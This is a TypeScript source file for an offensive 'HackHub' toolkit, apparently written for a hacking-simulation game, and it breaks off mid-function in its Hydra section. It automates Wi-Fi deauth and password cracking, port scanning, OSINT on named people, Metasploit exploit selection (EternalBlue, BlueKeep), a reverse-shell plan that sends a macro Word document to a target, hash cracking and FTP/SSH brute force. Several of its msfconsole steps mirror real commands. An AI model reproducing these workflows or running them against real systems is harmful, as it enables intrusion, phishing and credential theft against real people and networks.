// main.ts — All-in-One HackHub Toolkit (v2)
// Shared intel store: out/intel.json  (human-readable mirror: out/intel.md)
// Tools: wifi, net, domain, name, exploit, revtcp, john, hydra,
//        dirhunter+curl, geo+wigle, subfinder, nuclei, waybackurls, mxlookup

// ===========================================================================================
// Shared helpers Please do Name me if you choose to post in a video or in any form of media
// ===========================================================================================

async function sh(cmd: string): Promise<string> {
  try {
    const out: any = await Shell.Process.exec(cmd, { silent: true });
    if (typeof out === "string") return out;
    if (out == null) return "";
    if (typeof out.stdout === "string") return out.stdout;
    if (typeof out.output === "string") return out.output;
    return String(out);
  } catch (e) {
    return `[error] ${e}`;
  }
}

function isValidIp(ip: string): boolean {
  return (
    /^(\d{1,3}\.){3}\d{1,3}$/.test(ip) &&
    ip.split(".").every((o) => Number(o) >= 0 && Number(o) <= 255)
  );
}

async function withTimeout<T>(
  p: Promise<T>,
  ms: number,
  label: string
): Promise<T | null> {
  let done = false;
  const wrapped = p.then((v) => {
    done = true;
    return v;
  });
  const timer = (async () => {
    await sleep(ms);
    if (!done) {
      println({ text: `[timeout] ${label} > ${ms}ms`, color: "yellow" });
      return null;
    }
    return await wrapped;
  })();
  return Promise.race([wrapped, timer]);
}

// =====================================================================
// Intel store  (out/intel.json + out/intel.md)
// =====================================================================

const INTEL_PATH = "out/intel.json";

interface Intel {
  domains: string[];
  subdomains: string[];
  ips: string[];
  emails: string[];
  social: string[];
  urls: string[];
  creds: Array<{ user: string; pass: string; service: string }>;
  notes: string[];
}

function emptyIntel(): Intel {
  return {
    domains: [],
    subdomains: [],
    ips: [],
    emails: [],
    social: [],
    urls: [],
    creds: [],
    notes: [],
  };
}

async function loadIntel(): Promise<Intel> {
  try {
    const raw = await FileSystem.ReadFile(INTEL_PATH);
    const j = JSON.parse(raw);
    // Defensive: make sure all keys exist
    const base = emptyIntel();
    return { ...base, ...j };
  } catch {
    return emptyIntel();
  }
}

function mergeUnique(target: string[], items: string[]) {
  for (const it of items) {
    const s = (it ?? "").trim();
    if (s && !target.includes(s)) target.push(s);
  }
}

function mergeCreds(
  target: Array<{ user: string; pass: string; service: string }>,
  items: Array<{ user: string; pass: string; service: string }>
) {
  for (const c of items) {
    if (!c.user || !c.pass) continue;
    const exists = target.some(
      (x) => x.user === c.user && x.pass === c.pass && x.service === c.service
    );
    if (!exists) target.push(c);
  }
}

async function saveIntel(intel: Intel) {
  await FileSystem.Mkdir("out", { recursive: true });
  await FileSystem.WriteFile(INTEL_PATH, JSON.stringify(intel, null, 2));

  const md: string[] = [
    "# Intelligence Summary",
    "",
    `_Updated: ${new Date().toISOString()}_`,
    "",
    "## Domains",
    ...(intel.domains.length ? intel.domains.map((d) => `- ${d}`) : ["_(none)_"]),
    "",
    "## Subdomains",
    ...(intel.subdomains.length ? intel.subdomains.map((s) => `- ${s}`) : ["_(none)_"]),
    "",
    "## IPs",
    ...(intel.ips.length ? intel.ips.map((i) => `- ${i}`) : ["_(none)_"]),
    "",
    "## Emails",
    ...(intel.emails.length ? intel.emails.map((e) => `- ${e}`) : ["_(none)_"]),
    "",
    "## Social",
    ...(intel.social.length ? intel.social.map((s) => `- ${s}`) : ["_(none)_"]),
    "",
    "## URLs",
    ...(intel.urls.length ? intel.urls.map((u) => `- ${u}`) : ["_(none)_"]),
    "",
    "## Credentials",
    ...(intel.creds.length
      ? intel.creds.map((c) => `- \`${c.user}:${c.pass}\` @ ${c.service}`)
      : ["_(none)_"]),
    "",
    "## Notes",
    ...(intel.notes.length ? intel.notes.map((n) => `- ${n}`) : ["_(none)_"]),
    "",
  ];
  await FileSystem.WriteFile("out/intel.md", md.join("\n"));
}
//Made By XxGeodudexX Made only in 16 Hours(because of work)
async function showIntel() {
  await Shell.clear();
  println({ text: "=== Intel Summary ===", color: "green" });
  newLine();
  const intel = await loadIntel();
  println(`Domains    : ${intel.domains.length}`);
  println(`Subdomains : ${intel.subdomains.length}`);
  println(`IPs        : ${intel.ips.length}`);
  println(`Emails     : ${intel.emails.length}`);
  println(`Social     : ${intel.social.length}`);
  println(`URLs       : ${intel.urls.length}`);
  println(`Creds      : ${intel.creds.length}`);
  println(`Notes      : ${intel.notes.length}`);
  newLine();
  println({ text: "--- Domains ---", color: "cyan" });
  intel.domains.forEach((d) => println(`  ${d}`));
  println({ text: "--- Subdomains ---", color: "cyan" });
  intel.subdomains.forEach((s) => println(`  ${s}`));
  println({ text: "--- IPs ---", color: "cyan" });
  intel.ips.forEach((i) => println(`  ${i}`));
  println({ text: "--- Emails ---", color: "cyan" });
  intel.emails.forEach((e) => println(`  ${e}`));
  println({ text: "--- Social ---", color: "cyan" });
  intel.social.forEach((s) => println(`  ${s}`));
  println({ text: "--- URLs ---", color: "cyan" });
  intel.urls.slice(0, 50).forEach((u) => println(`  ${u}`));
  if (intel.urls.length > 50) println(`  … and ${intel.urls.length - 50} more`);
  println({ text: "--- Creds ---", color: "cyan" });
  intel.creds.forEach((c) => println(`  ${c.user}:${c.pass} @ ${c.service}`));
  println({ text: "--- Notes ---", color: "cyan" });
  intel.notes.forEach((n) => println(`  - ${n}`));
  newLine();
  println({ text: "Full data: out/intel.json  /  out/intel.md", color: "green" });
}

// =====================================================================
// 1) Wi-Fi hack
// =====================================================================

async function wifiHack() {
  await Shell.clear();
  println({ text: "=== Wi-Fi Hack ===", color: "green" });
  newLine();

  const ifaces = await Networking.Wifi.GetInterfaces();
  const mon = ifaces.find((i) => i.monitor);
  if (!mon) {
    println({ text: "No monitor-mode interface found.", color: "red" });
    return;
  }
  println(`[wifi] Interface: ${mon.name}`);

  println("[wifi] Scanning…");
  const networks = await Networking.Wifi.Scan(mon.name);
  if (!networks.length) {
    println({ text: "No networks found.", color: "red" });
    return;
  }

  printTable(
    networks.map((n, i) => ({
      "#": i,
      SSID: n.ssid,
      BSSID: n.bssid,
      Ch: n.channel,
      Signal: n.signal,
    }))
  );

  const pick = await prompt("Pick # (or SSID): ");
  const asNum = Number(pick);
  const target =
    (!Number.isNaN(asNum) && networks[asNum]) ||
    networks.find((n) => n.ssid === pick);
  if (!target) {
    println({ text: "Target not found.", color: "red" });
    return;
  }
  println(`[wifi] Target: ${target.ssid} (${target.bssid}) ch${target.channel}`);

  println("[wifi] Deauth…");
  await Networking.Wifi.Deauth(mon.name, target.bssid);

  println("[wifi] Capturing handshake…");
  const pcap = await Networking.Wifi.CaptureHandshake(mon.name, target.bssid);
  println(`[wifi] Saved: ${pcap}`);

  println("[wifi] Cracking…");
  const password = await Crypto.Hashcat.Decrypt(pcap);
  println({ text: `[wifi] PASSWORD: ${password}`, color: "green" });

  const yn = await prompt({ label: "Connect now? (y/N): " });
  if (yn?.toLowerCase().startsWith("y")) {
    await Networking.Wifi.Connect(target.bssid, password);
    println({ text: "[wifi] Connected.", color: "green" });
  }

  // Save to intel
  const intel = await loadIntel();
  mergeCreds(intel.creds, [{ user: target.ssid, pass: password, service: "wifi" }]);
  intel.notes.push(`wifi: ${target.ssid} (${target.bssid}) => ${password}`);
  await saveIntel(intel);

  // Also keep a dedicated artifact
  await FileSystem.WriteFile(
    "out/wifi-result.json",
    JSON.stringify({ ssid: target.ssid, bssid: target.bssid, pcap, password }, null, 2)
  );
  println("[wifi] Merged into out/intel.json");
}

// =====================================================================
// 2) Network scan
// =====================================================================

async function networkScan() {
  await Shell.clear();
  println({ text: "=== Network Scan + net_tree ===", color: "green" });
  newLine();

  const ip = (await prompt("Target IP: "))?.trim();
  if (!ip) { println({ text: "No IP given.", color: "red" }); return; }
  if (!(await Networking.IsIp(ip))) {
    println({ text: `Invalid IP: ${ip}`, color: "red" }); return;
  }
  println(`[+] Valid IP: ${ip}`);

  const subnet = await Networking.GetSubnet(ip);
  if (!subnet) {
    println({ text: `No subnet for ${ip}`, color: "red" }); return;
  }
  println(`[net] LAN IP: ${subnet.lanIp}`);

  try {
    const r = await subnet.GetRouter();
    println(`[net] Router: ${(r as any)?.ip ?? String(r)}`);
  } catch {}

  println("\n[*] dig…");
  const digOut = await sh(`dig ${ip}`);
  println(digOut);

  const ports = await subnet.GetPorts();
  if (!ports.length) {
    println("[net] No open ports.");
  } else {
    const rows: any[] = [];
    for (const p of ports) {
      const d = await subnet.GetPortData(p);
      rows.push({
        Port: p,
        Service: d?.service ?? "?",
        Version: d?.version ?? "?",
        Target: d?.target ?? ip,
      });
    }
    printTable(rows);
  }

  println("\n[*] nmap -sV…");
  const nmapOut = await sh(`nmap ${ip} -sV`);
  println(nmapOut);

  println("\n[*] net_tree.py…");
  const tree = await sh(`python3 net_tree.py ${ip}`);
  println(tree);

  await FileSystem.WriteFile(
    `out/net-${ip}.txt`,
    [
      `IP: ${ip}`,
      `LAN IP: ${subnet.lanIp}`,
      "",
      "=== dig ===", digOut ?? "",
      "",
      "=== nmap -sV ===", nmapOut ?? "",
      "",
      "=== net_tree ===", tree ?? "",
    ].join("\n")
  );
  println(`[+] Saved out/net-${ip}.txt`);

  // Merge to intel
  const intel = await loadIntel();
  mergeUnique(intel.ips, [ip, subnet.lanIp]);
  if (nmapOut) {
    for (const m of nmapOut.matchAll(/\b(\d+\.\d+\.\d+\.\d+)\b/g)) {
      if (!m[1].endsWith(".0")) intel.ips.push(m[1]);
    }
  }
  await saveIntel(intel);
  println("[+] Merged IPs into out/intel.json");
}

// =====================================================================
// 3) Domain recon
// =====================================================================

async function domainRecon() {
  await Shell.clear();
  println({ text: "=== Domain Recon ===", color: "green" });
  newLine();

  const domain = (await prompt("Domain (e.g. freshfoods.com): "))?.trim();
  if (!domain) { println({ text: "No domain given.", color: "red" }); return; }

  const report: string[] = [`# Domain Recon — ${domain}`, ""];
  const intel = await loadIntel();
  mergeUnique(intel.domains, [domain]);

  println("[*] nslookup…");
  const dns = await sh(`nslookup ${domain}`);
  println(dns);
  let ip = "";
  const ipM = dns.match(/Address:\s*(\d+\.\d+\.\d+\.\d+)/i);
  if (ipM) {
    ip = ipM[1];
    println({ text: `[+] IP: ${ip}`, color: "green" });
    mergeUnique(intel.ips, [ip]);
  }
  report.push("## nslookup", "```", dns.trim(), "```", "");

  println("\n[*] whois…");
  const who = await sh(`whois ${domain}`);
  println(who);
  report.push("## whois", "```", who.trim(), "```", "");

  // Extract emails from whois
  for (const m of who.matchAll(/[\w.+-]+@[\w.-]+\.\w+/g)) {
    mergeUnique(intel.emails, [m[0]]);
  }

  println("\n[*] lynx…");
  const lynxOut = await sh(`lynx ${domain}`);
  println(lynxOut);
  report.push("## lynx", "```", lynxOut.trim(), "```", "");

  println("\n[*] dirhunter…");
  const dirOut = await sh(`dirhunter ${domain}`);
  println(dirOut);
  report.push("## dirhunter", "```", dirOut.trim(), "```", "");

  const paths: string[] = [];
  for (const line of dirOut.split("\n")) {
    const m =
      line.match(/^\s*(\/\S+)\s+\d{3}/) ||
      line.match(/(?:Found|FOUND|found)[:\s]+(\/\S+)/);
    if (m) paths.push(m[1]);
  }
  if (paths.length) {
    newLine();
    println({ text: "=== dirhunter paths ===", color: "yellow" });
    paths.forEach((p) => println(`  ${p}`));
    mergeUnique(intel.urls, paths.map((p) => `http://${domain}${p}`));
  }

  await FileSystem.WriteFile(
    `out/domain-${domain.replace(/[^a-z0-9.-]/gi, "_")}.md`,
    report.join("\n")
  );
  println({ text: `[+] Saved domain report`, color: "green" });

  await saveIntel(intel);
  println("[+] Merged into out/intel.json");

  if (ip) {
    const yn = await prompt({ label: `\nnmap ${ip} -sV? (y/N): ` });
    if (yn?.toLowerCase().startsWith("y")) {
      const nm = await sh(`nmap ${ip} -sV`);
      println(nm);
      await FileSystem.WriteFile(`out/domain-${domain}-nmap.txt`, nm);
      // Merge discovered IPs
      const intel2 = await loadIntel();
      for (const m of nm.matchAll(/\b(\d+\.\d+\.\d+\.\d+)\b/g)) {
        if (!m[1].endsWith(".0")) intel2.ips.push(m[1]);
      }
      await saveIntel(intel2);
    }
  }
}

// =====================================================================
// 4) Name OSINT (lynx)
// =====================================================================

interface LynxResult {
  target: string;
  ips: string[];
  emails: string[];
  accounts: string[];
  info: string[];
}

function parseLynx(raw: string): LynxResult {
  const res: LynxResult = { target: "", ips: [], emails: [], accounts: [], info: [] };
  let section = "";
  for (const line of raw.split("\n")) {
    const t = line.trim();
    if (!t) continue;

    const tm = t.match(/^Target:\s*(.+)$/i);
    if (tm) { res.target = tm[1].trim(); continue; }

    if (/^Scanning social media/i.test(t)) { section = "accounts"; continue; }
    if (/^Searching for contact/i.test(t)) { section = "emails"; continue; }
    if (/^Checking for IP address/i.test(t)) { section = "ips"; continue; }
    if (/^Locating physical address/i.test(t)) { section = "physical"; continue; }
    if (/^Searching web for additional/i.test(t)) { section = "info"; continue; }

    if (/^No data found\.?$/i.test(t)) continue;
    if (/^-+$/.test(t)) continue;

    const ipM = t.match(/^IP Addresses\s*:\s*(.+)$/i);
    if (ipM) {
      for (const p of ipM[1].split(/[,;\s]+/))
        if (/^\d+\.\d+\.\d+\.\d+$/.test(p)) res.ips.push(p);
      continue;
    }
    const emM = t.match(/^Email\(s\)\s*:\s*(.+)$/i);
    if (emM) {
      for (const p of emM[1].split(/[,;\s]+/))
        if (p.includes("@")) res.emails.push(p);
      continue;
    }
    const acM = t.match(/^Accounts\s*:\s*(.+)$/i);
    if (acM) { res.accounts.push(acM[1].trim()); continue; }
    const inM = t.match(/^Info\(s\)\s*:\s*(.+)$/i);
    if (inM) { res.info.push(inM[1].trim()); continue; }

    if (section === "info" && !/^[A-Z][a-z]+.*:/.test(t)) {
      res.info.push(t);
    }
  }
  return res;
}

async function nameOsint() {
  await Shell.clear();
  println({ text: "=== Name OSINT (lynx) ===", color: "green" });
  newLine();

  const name = (await prompt("Name / handle: "))?.trim();
  if (!name) { println({ text: "No name given.", color: "red" }); return; }

  println(`[*] lynx ${name}`);
  const raw = await sh(`lynx ${name}`);
  if (!raw || !raw.trim()) {
    println("[!] lynx returned nothing."); return;
  }

  const p = parseLynx(raw);
  newLine();
  println({ text: "=== Parsed ===", color: "yellow" });
  if (p.target) println(`Target   : ${p.target}`);
  if (p.ips.length) println(`IPs      : ${p.ips.join(", ")}`);
  if (p.emails.length) println(`Emails   : ${p.emails.join(", ")}`);
  if (p.accounts.length) println(`Accounts : ${p.accounts.join("; ")}`);
  if (p.info.length) {
    println("Info     :");
    for (const i of p.info) println(`  - ${i}`);
  }

  const intel = await loadIntel();
  mergeUnique(intel.ips, p.ips);
  mergeUnique(intel.emails, p.emails);
  mergeUnique(intel.social, p.accounts);
  for (const i of p.info) intel.notes.push(`name(${name}): ${i}`);
  await saveIntel(intel);

  const safe = name.replace(/[^a-z0-9]/gi, "_");
  await FileSystem.WriteFile(
    `out/lynx-${safe}.json`,
    JSON.stringify({ raw, parsed: p }, null, 2)
  );
  println({ text: `[+] Merged into out/intel.json`, color: "green" });

  if (p.ips.length) {
    const yn = await prompt({ label: `\nScan discovered IP(s)? (y/N): ` });
    if (yn?.toLowerCase().startsWith("y")) {
      for (const ip of p.ips) {
        println(`\n[*] nmap -sV ${ip}`);
        println(await sh(`nmap ${ip} -sV`));
      }
    }
  }
}

// =====================================================================
// 5) Exploit chain
// =====================================================================

const MSF_MODULES: Record<string, { search: string; modules: string[] }> = {
  openssh: { search: "ssh", modules: ["auxiliary/scanner/ssh/ssh_login"] },
  apache:  { search: "http", modules: ["exploits/http/nginx_chunked_size", "exploit/multi/http/apache_normalize_path_rce"] },
  nginx:   { search: "http", modules: ["exploits/http/nginx_chunked_size", "exploit/multi/http/apache_normalize_path_rce"] },
  mysql:   { search: "mysql", modules: ["auxiliary/scanner/mysql/mysql_login"] },
  mariadb: { search: "mysql", modules: ["auxiliary/scanner/mysql/mysql_login"] },
  rdp:     { search: "rdp", modules: ["exploit/rdp/cve_2019_0708_bluekeep"] },
  smtp:    { search: "smtp", modules: ["auxiliary/scanner/smtp/smtp_enum"] },
  telnet:  { search: "telnet", modules: ["exploit/telnet/telnet_access"] },
  pop3:    { search: "Dovecot-pop3d", modules: ["auxiliary/scanner/pop3/capture"] },
  vsftpd:  { search: "vsftpd", modules: ["auxiliary/dos/ftp/vsftpd"] },
  imap:    { search: "imap", modules: ["auxiliary/scanner/imap/imap_login"] },
  smb:     { search: "smb", modules: ["exploit/windows/smb/ms17_010_eternalblue"] },
};

function getSearchKeyword(v: string): string | null {
  const s = (v ?? "").toLowerCase();
  if (s.includes("apache"))   return "apache";
  if (s.includes("mariadb"))  return "mariadb";
  if (s.includes("mysql"))    return "mysql";
  if (s.includes("openssh"))  return "openssh";
  if (s.includes("vsftpd"))   return "vsftpd";
  if (s.includes("postfix"))  return "smtp";
  if (s.includes("courier"))  return "imap";
  if (s.includes("dovecot"))  return "pop3";
  if (s.includes("freerdp"))  return "rdp";
  if (s.includes("telnet"))   return "telnet";
  if (s.includes("nginx"))    return "nginx";
  if (s.includes("smb") || s.includes("microsoft-ds")) return "smb";
  return null;
}

function getPureVersion(v: string): string {
  if (!v) return "1.0.0";
  const m = v.match(/\d+\.\d+(?:\.\d+)*/);
  return m ? m[0] : "1.0.0";
}

interface PortRow { port: number; state: string; service: string; version: string; }

function parseNmapRows(out: string): PortRow[] {
  const rows: PortRow[] = [];
  for (const line of out.split("\n")) {
    const m = line.match(/^\s*(\d+)\s+(OPEN|CLOSE|FORWARDED|FILTERED)\s+(\S+)\s*(.*?)\s*(\d+\.\d+\.\d+\.\d+)\s*$/i);
    if (!m) continue;
    const state = m[2].toUpperCase();
    if (state !== "OPEN" && state !== "FORWARDED") continue;
    rows.push({ port: Number(m[1]), state, service: m[3], version: m[4].trim() });
  }
  return rows;
}

async function exploitChain() {
  await Shell.clear();
  println({ text: "=== Exploit Chain ===", color: "green" });
  newLine();

  const ip = (await prompt("Target IP: "))?.trim();
  if (!ip) return;
  if (!(await Networking.IsIp(ip))) {
    println({ text: `Invalid IP: ${ip}`, color: "red" }); return;
  }
  println(`[ok] ${ip}`);

  const intel = await loadIntel();
  mergeUnique(intel.ips, [ip]);

  let ports: number[] = [];
  const versionByPort: Record<number, string> = {};
  const subnet = await withTimeout(Networking.GetSubnet(ip), 10000, "GetSubnet");
  if (subnet) {
    const sdkPorts = await withTimeout(subnet.GetPorts(), 10000, "GetPorts");
    if (sdkPorts?.length) {
      ports = sdkPorts;
      for (const p of ports) {
        const d = await withTimeout(subnet.GetPortData(p), 3000, `GetPortData(${p})`);
        if (d?.version) versionByPort[p] = d.version;
      }
    }
  }
  if (!ports.length) {
    const nmapOut = await withTimeout(sh(`nmap ${ip} -sV`), 30000, "nmap");
    if (nmapOut) {
      const rows = parseNmapRows(nmapOut);
      ports = rows.map((r) => r.port);
      for (const r of rows) versionByPort[r.port] = r.version;
    }
  }
  if (!ports.length) {
    println({ text: "[!] No open ports.", color: "red" });
    await saveIntel(intel);
    return;
  }

  const candidates: Array<{ port: number; keyword: string; version: string; search: string; modules: string[] }> = [];
  for (const p of ports) {
    const kw = getSearchKeyword(versionByPort[p] ?? "");
    if (!kw) continue;
    const spec = MSF_MODULES[kw];
    if (!spec) continue;
    candidates.push({
      port: p, keyword: kw, version: getPureVersion(versionByPort[p] ?? ""),
      search: spec.search, modules: spec.modules,
    });
  }
  if (!candidates.length) {
    println({ text: "[!] No known module.", color: "red" });
    await saveIntel(intel);
    return;
  }

  println(`\n🎯 Candidates:`);
  candidates.forEach((c, i) =>
    println(`[${i}] ${c.keyword} @ ${c.port} v${c.version} → search "${c.search}"`)
  );

  const idx = Number((await prompt("\nPick #: "))?.trim());
  if (Number.isNaN(idx) || idx < 0 || idx >= candidates.length) {
    println("Invalid."); return;
  }
  const t = candidates[idx];
//made by XxGeodudexX
  const plan = [
    `# Exploit plan for ${ip}`,
    `# Port: ${t.port}  Service: ${t.keyword}  Version: ${t.version}`,
    `# Search term: ${t.search}`,
    "",
    "msfconsole",
    `search ${t.search}`,
    "use 0",
    `set RHOST ${ip}`,
    `set RPORT ${t.port}`,
    `set VERSION ${t.version}`,
    "exploit",
    "",
    "# After exploit succeeds:",
    "explorer", "ls", "cat etc/passwd", "rootgrab etc/passwd", "exit",
  ].join("\n");
  await FileSystem.WriteFile(`out/exploit-plan-${ip}.txt`, plan);

  println("\n" + "=".repeat(60));
  println({ text: "TYPE THESE IN THE TERMINAL", color: "green" });
  println("=".repeat(60));
  newLine();
  println({ text: "msfconsole", color: "yellow" });
  println({ text: `search ${t.search}`, color: "yellow" });
  println({ text: "use 0", color: "yellow" });
  println({ text: `set RHOST ${ip}`, color: "yellow" });
  println({ text: `set RPORT ${t.port}`, color: "yellow" });
  println({ text: `set VERSION ${t.version}`, color: "yellow" });
  println({ text: "exploit", color: "yellow" });
  newLine();
  println({ text: "Module at index 0 should be:", color: "cyan" });
  println(`  ${t.modules[0]}`);

  intel.notes.push(
    `exploit candidate: ${t.keyword}@${t.port} on ${ip} (v${t.version}) → search "${t.search}"`
  );
  await saveIntel(intel);
  println({ text: `[+] Saved plan + merged to out/intel.json`, color: "green" });
}

// =====================================================================
// 6) Reverse TCP plan
// =====================================================================

const LHOST_DEFAULT = "192.168.1.2";
const LPORT_DEFAULT = 4444;
const PAYLOAD = "bearos/meterpreter/reverse_tcp";

async function reverseTcp() {
  await Shell.clear();
  println({ text: "=== Reverse TCP (office_word_macro) ===", color: "green" });
  newLine();

  println(`[step] detecting our LAN IP…`);
  const net = await withTimeout(sh(`ifconfig`), 5000, "ifconfig");
  let lhost = LHOST_DEFAULT;
  if (net && net.match(/inet\s+(\d+\.\d+\.\d+\.\d+)/)) {
    const m = net.match(/inet\s+(\d+\.\d+\.\d+\.\d+)/);
    if (m && m[1].startsWith("192.168.")) {
      lhost = m[1];
      println(`[ok] detected LAN IP: ${lhost}`);
    }
  }
  if (lhost === LHOST_DEFAULT) println(`[ok] using configured LHOST: ${lhost}`);

  const lportStr = (await prompt(`LPORT [${LPORT_DEFAULT}]: `))?.trim();
  const lport = lportStr ? Number(lportStr) : LPORT_DEFAULT;
  if (Number.isNaN(lport) || lport < 1 || lport > 65535) {
    println({ text: "Invalid LPORT.", color: "red" }); return;
  }
  println(`[ok] LHOST=${lhost}  LPORT=${lport}`);

  println("\n" + "=".repeat(60));
  println({ text: "STEP 1 — msfconsole commands (paste these)", color: "green" });
  println("=".repeat(60));
  newLine();
  println({ text: "msfconsole", color: "yellow" });
  println({ text: "search office_word_macro", color: "yellow" });
  println({ text: "use exploit/multi/fileformat/office_word_macro", color: "yellow" });
  println({ text: `set payload ${PAYLOAD}`, color: "yellow" });
  println({ text: "show options", color: "yellow" });
  println({ text: `set LHOST ${lhost}`, color: "yellow" });
  println({ text: `set LPORT ${lport}`, color: "yellow" });
  println({ text: "run", color: "yellow" });
  println({ text: "handler", color: "yellow" });
  newLine();
  println({ text: "After `run`:", color: "cyan" });
  println("  - msfconsole creates a .docx file (e.g. Documents/…/something.docx)");
  println("  - Note the file path it prints");
  newLine();
  println({ text: "STEP 2 — send the .docx to the target", color: "green" });
  println("  - Use the game's mail/send method");
  newLine();
  println({ text: "STEP 3 — wait for connection", color: "green" });
  println("  - `handler` is listening on " + lport);
  newLine();
  println({ text: "STEP 4 — interact", color: "green" });
  println("  Ctrl+C → show sessions → session 1");
  newLine();
  println({ text: "STEP 5 — post-exploit", color: "green" });
  println("  explorer / ls / cat etc/passwd / rootgrab etc/passwd / exit");
  newLine();

  const plan = [
    `# Reverse TCP Plan`,
    `LHOST: ${lhost}`, `LPORT: ${lport}`, `Payload: ${PAYLOAD}`,
    "",
    "## msfconsole",
    "msfconsole",
    "search office_word_macro",
    "use exploit/multi/fileformat/office_word_macro",
    `set payload ${PAYLOAD}`,
    `set LHOST ${lhost}`, `set LPORT ${lport}`,
    "run", "handler",
    "",
    "## After run",
    "- Note the generated .docx path",
    "- Send the .docx to the target",
    "- Wait for connection",
    "- Ctrl+C to background handler",
    "- show sessions", "- session 1",
    "",
    "## Post-exploit",
    "explorer", "ls", "cat etc/passwd", "rootgrab etc/passwd", "exit",
  ].join("\n");
  await FileSystem.WriteFile(`out/reverse-tcp-plan.txt`, plan);
  println({ text: `[+] Saved out/reverse-tcp-plan.txt`, color: "green" });

  const intel = await loadIntel();
  mergeUnique(intel.ips, [lhost]);
  intel.notes.push(`reverse-tcp plan: LHOST=${lhost} LPORT=${lport}`);
  await saveIntel(intel);

  const tryOneShot = (await prompt({ label: "Try one-shot file generation? (y/N): " }))?.trim();
  if (tryOneShot?.toLowerCase().startsWith("y")) {
    const cmds = [
      "search office_word_macro",
      "use exploit/multi/fileformat/office_word_macro",
      `set payload ${PAYLOAD}`,
      `set LHOST ${lhost}`, `set LPORT ${lport}`,
      "run", "exit",
    ].join("; ");
    println(`\n[*] msfconsole -x "${cmds}"`);
    const out = await withTimeout(
      sh(`msfconsole -x "${cmds.replace(/"/g, '\\"')}"`),
      60000, "msfconsole -x"
    );
    println(out ?? "(no output)");
    const fileM = (out ?? "").match(/([\w./-]+\.(?:docx|doc|rtf|pdf))/i);
    if (fileM) {
      println({ text: `\n[+] Generated file: ${fileM[1]}`, color: "green" });
      await FileSystem.WriteFile(`out/reverse-tcp-file.txt`, fileM[1]);
    }
  }
}

// =====================================================================
// 7) John batch cracker
// =====================================================================
//made by XxGeodudexX
async function johnBatch() {
  await Shell.clear();
  println({ text: "=== John Batch Cracker ===", color: "green" });
  newLine();

  let raw: string;
  try {
    raw = await FileSystem.ReadFile("pw dec.txt");
  } catch (e) {
    println({ text: `[!] Could not read "pw dec.txt": ${e}`, color: "red" }); return;
  }

  const hashes = raw.split(/\r?\n/).map((l) => l.trim())
    .filter((l) => l.length > 0 && !l.startsWith("#"));
  if (!hashes.length) {
    println({ text: "[!] 'pw dec.txt' is empty.", color: "yellow" }); return;
  }

  println(`[+] Loaded ${hashes.length} hash(es)`);
  newLine();

  const results: Array<{ hash: string; password: string | null; raw: string }> = [];
  for (let i = 0; i < hashes.length; i++) {
    const h = hashes[i];
    println({ text: `[${i + 1}/${hashes.length}] john ${h}`, color: "cyan" });
    const out = await sh(`john ${h}`);
    const m = out.match(/Cracked:\s*(\S+)/i);
    const password = m ? m[1] : null;
    if (password) println({ text: `  ✅ ${password}`, color: "green" });
    else {
      println({ text: `  ❌ not cracked`, color: "red" });
      if (out.trim()) println(`     ${out.trim()}`);
    }
    results.push({ hash: h, password, raw: out });
  }

  const lines: string[] = [`# John batch results — ${results.length} hash(es)`, ""];
  let cracked = 0;
  const intel = await loadIntel();
  for (const r of results) {
    if (r.password) {
      lines.push(`${r.hash} => ${r.password}`);
      cracked++;
      mergeCreds(intel.creds, [{ user: "john-cracked", pass: r.password, service: "hash" }]);
      intel.notes.push(`john: ${r.hash.slice(0, 16)}… => ${r.password}`);
    } else {
      lines.push(`${r.hash} => [NOT CRACKED]`);
    }
  }
  lines.push("", `# Cracked: ${cracked}/${results.length}`);

  await FileSystem.WriteFile("out/dec pw.txt", lines.join("\n"));
  await saveIntel(intel);

  newLine();
  println({
    text: `[+] Done. Cracked ${cracked}/${results.length}. Merged to out/intel.json`,
    color: "green",
  });
  printTable(
    results.map((r, i) => ({
      "#": i + 1,
      Hash: r.hash.slice(0, 12) + (r.hash.length > 12 ? "…" : ""),
      Password: r.password ?? "—",
    }))
  );
}

// =====================================================================
// 8) Hydra → FTP/SSH
// =====================================================================

const WORDLIST = "/home/Admin/downloads/wordlist.lst";

function parseUsers(out: string): string[] {
  const users: string[] = [];
  for (const line of out.split(/\r?\n/)) {
    const m = line.match(/^\|\s*([^\s|][^|]*?)\s*\|$/);
    if (!m) continue;
    const val = m[1].trim();
    if (/^username$/i.test(val)) continue;
    if (!val) continue;
    if (/^[-+]+$/.test(val)) continue;
    users.push(val);
  }
  return Array.from(new Set(users));
}

function parseHydraCreds(out: string): Array<{ user: string; pass: string }> {
  const creds: Array<{ user: string; pass: string }> = [];
  for (const line of out.split(/\r?\n/)) {
    const two = line.match(/^\|\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|$/);
    if (!two) continue;
    const u = two[1].trim();
    const p = two[2].trim();
    if (/^user$/i.test(u)) continue;
    if (/^password$/i.test(p)) continue;
    if (/^[-+]+$/.test(u)) continue;
    creds.push({ user: u, pass: p });
  }
  return creds;
}

async function hydraFtpSsh() {
  await Shell.clear();
  println({ text: "=== Hydra → FTP/SSH Chain ===", color: "green" });
  newLine();

  println("Protocol:"); println("  1) FTP"); println("  2) SSH");
  const protoPick = (await prompt("Pick 1-2: "))?.trim();
  const protocol = protoPick === "2" ? "ssh" : "ftp";
  println(`[+] Protocol: ${protocol.toUpperCase()}`);

  const ip = (await prompt("Target IP: "))?.trim();
  if (!ip) return;
  if (!isValidIp(ip) || !(await Networking.IsIp(ip))) {
    println({ text: `Invalid IP: ${ip}`, color: "red" }); return;
  }

  const defaultPort = protocol === "ssh" ? 22 : 21;
  const portStr = (await prompt(`Port [${defaultPort}]: `))?.trim();
  const port = portStr ? Number(portStr) : defaultPort;
  if (Number.isNaN(port) || port < 1 || port > 65535) {
    println({ text: "Invalid port.", color: "red" }); return;
  }

  println(`[+] Target: ${ip}:${port}`);
  println(`[+] Wordlist: ${WORDLIST}`);

  const outFile = protocol === "ssh" ? "out/ssh.txt" : "out/ftp.txt";
  await FileSystem.Mkdir("out", { recursive: true });

  const log: string[] = [
    `# Hydra → ${protocol.toUpperCase()} log`,
    `# Target: ${ip}:${port}`,
    `# Wordlist: ${WORDLIST}`, "",
  ];
//made by XxGeodudexX
  println("\n[*] python3 pyUserEnum.py…");
  const enumOut = await sh(`python3 pyUserEnum.py ${ip}`);
  println(enumOut || "(no output)");

  const enumUsers = parseUsers(enumOut);
  const defaultUsers =
    protocol === "ssh"
      ? ["root", "admin", "guest", "user"]
      : ["anonymous", "guest", "root", "admin"];

  let users: string[] = [];
  if (enumUsers.length && defaultUsers.length) {
    println("\nUser source:");
